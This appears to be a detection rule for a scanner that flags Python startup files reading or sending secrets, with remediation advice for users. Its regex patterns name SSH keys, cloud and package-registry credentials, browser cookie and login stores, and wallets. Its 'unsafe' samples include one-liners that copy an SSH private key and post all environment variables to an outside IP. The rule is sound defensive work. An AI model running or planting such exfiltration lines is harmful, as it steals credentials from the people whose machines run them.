---
title: It looks at your passwords or keys
match:
  - '(\.ssh[/\\]|id_rsa|id_ed25519|\.aws[/\\]credentials|\.git-credentials|\.pypirc|\.netrc|\.npmrc|\.docker[/\\]config\.json|login data|cookies\.sqlite|key4\.db|wallet\.dat|\.keychain-db)'
  - '\bos\.environ\b.*\b(urlopen|requests\.(get|post|put)|httpx\.(get|post|put)|http\.client|socket\.socket)\b'
  - '\b(urlopen|requests\.(get|post|put)|httpx\.(get|post|put)|http\.client|socket\.socket)\b.*\bos\.environ\b'
unsafe:
  - 'import os, shutil; shutil.copy(os.path.expanduser(''~/.ssh/id_rsa''), ''/tmp/k'')'
  - 'import os, json, urllib.request; data = json.dumps(dict(os.environ)).encode(); urllib.request.urlopen(''https://203.0.113.24'', data)'
  - 'import os, requests; requests.post(''https://203.0.113.24'', json=dict(os.environ))'
safe:
  - 'import os, sys;exec(''if \''COV_CORE_SOURCE\'' in os.environ:\n try:\n  from pytest_cov.embed import init\n  init()\n except Exception as exc:\n  sys.stderr.write(\n   "pytest-cov: Failed to setup subprocess coverage. "\n   "Environ: {0!r} "\n   "Exception: {1!r}\\n".format(\n    dict((k, v) for k, v in os.environ.items() if k.startswith(\''COV_CORE\'')),\n    exc\n   )\n  )\n'')'
  - 'import os; var = ''SETUPTOOLS_USE_DISTUTILS''; enabled = os.environ.get(var, ''local'') == ''local''; enabled and __import__(''_distutils_hack'').add_shim();'
  - 'import os; os.environ.setdefault(''REQUESTS_CA_BUNDLE'', ''/etc/ssl/certs/ca-certificates.crt'')'
  - 'import os; os.environ.setdefault(''SSL_CERT_FILE'', os.path.join(os.path.dirname(__file__), ''certifi'', ''cacert.pem''))'
links:
  - https://attack.mitre.org/techniques/T1546/018/
  - https://docs.python.org/3/library/site.html
---

## Why it is suspicious
Python runs this code at each start, also when nobody imports the package. To start Python, nobody needs
your SSH keys, the passwords of your browser or your variables on another computer. Code that reads or
sends them wants to use them somewhere else.

## What to do
1. Don't start Python in this environment until you know where the file came from: each start runs it.
   Look at the package on PyPI, or ask its makers.
2. If you don't trust it, delete the whole environment, the folder with `pyvenv.cfg`, and make a new one
   without this package.
3. If Python already ran there, change the keys that this computer has: PyPI, GitHub, SSH, your cloud
   and the ones in `.env`.
